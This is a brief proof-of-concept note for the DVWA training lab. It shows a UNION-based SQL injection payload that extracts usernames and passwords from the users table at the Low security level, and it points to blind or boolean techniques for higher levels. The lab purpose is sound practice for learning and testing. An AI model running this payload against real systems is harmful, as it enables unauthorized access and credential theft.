# PoC: Extract usernames (example)
Steps:
1. Set DVWA to Low
2. In Vulnerable parameter submit: `1' UNION SELECT user, password FROM users -- -`
3. Observe returned values

(Replace with blind/boolean technique for higher security levels.)
